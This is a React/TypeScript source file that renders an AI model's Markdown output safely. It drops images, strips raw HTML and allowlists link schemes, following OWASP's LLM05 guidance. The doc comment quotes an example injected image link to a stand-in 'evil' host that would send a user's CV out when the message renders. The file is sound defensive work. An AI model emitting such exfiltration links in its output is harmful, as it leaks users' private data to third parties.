import Markdown from 'react-markdown';

// SECURITY: LLM05 (Improper Output Handling) — model Markdown rendered without images, raw HTML or non-web link schemes
// OWASP: Top 10 for LLM Applications 2025 (v2025.1, published November 2025)
// Confidence: MODERATE — blocks image-based data exfiltration and javascript: links; a link the model writes can still point to a hostile site
// Level: Moderate
// Declined: Level C (CSP, output classifier, sandboxed rendering) — no infrastructure for it in this demo
// Pattern: markdown_scheme_allowlist
// Requires layering: Content-Security-Policy header, system prompt design
// Applied by: llm-secure-patterns v1.0.0 / Output Validation and Sanitization
// Date applied: 2026-12-07

const ALLOWED_LINK_PROTOCOLS = ['http:', 'https:', 'mailto:'];

// Relative URLs (no scheme) are kept; anything else must be on the allowlist.
function allowLinkUrl(url: string): string {
  try {
    return ALLOWED_LINK_PROTOCOLS.includes(new URL(url, 'https://relative.invalid').protocol) ? url : '';
  } catch {
    return '';
  }
}

/** Renders assistant Markdown. Images are dropped: an injected `![](https://evil/?q=<cv data>)` would
 *  make the browser send the CV to a third party the moment the message renders. */
export const SafeMarkdown: React.FC<{ children: string }> = ({ children }) => (
  <Markdown
    disallowedElements={['img']}
    unwrapDisallowed
    urlTransform={allowLinkUrl}
    components={{
      a: ({ href, children: label }) => (
        <a href={href} target="_blank" rel="noopener noreferrer nofollow">
          {label}
        </a>
      ),
    }}
  >
    {children}
  </Markdown>
);
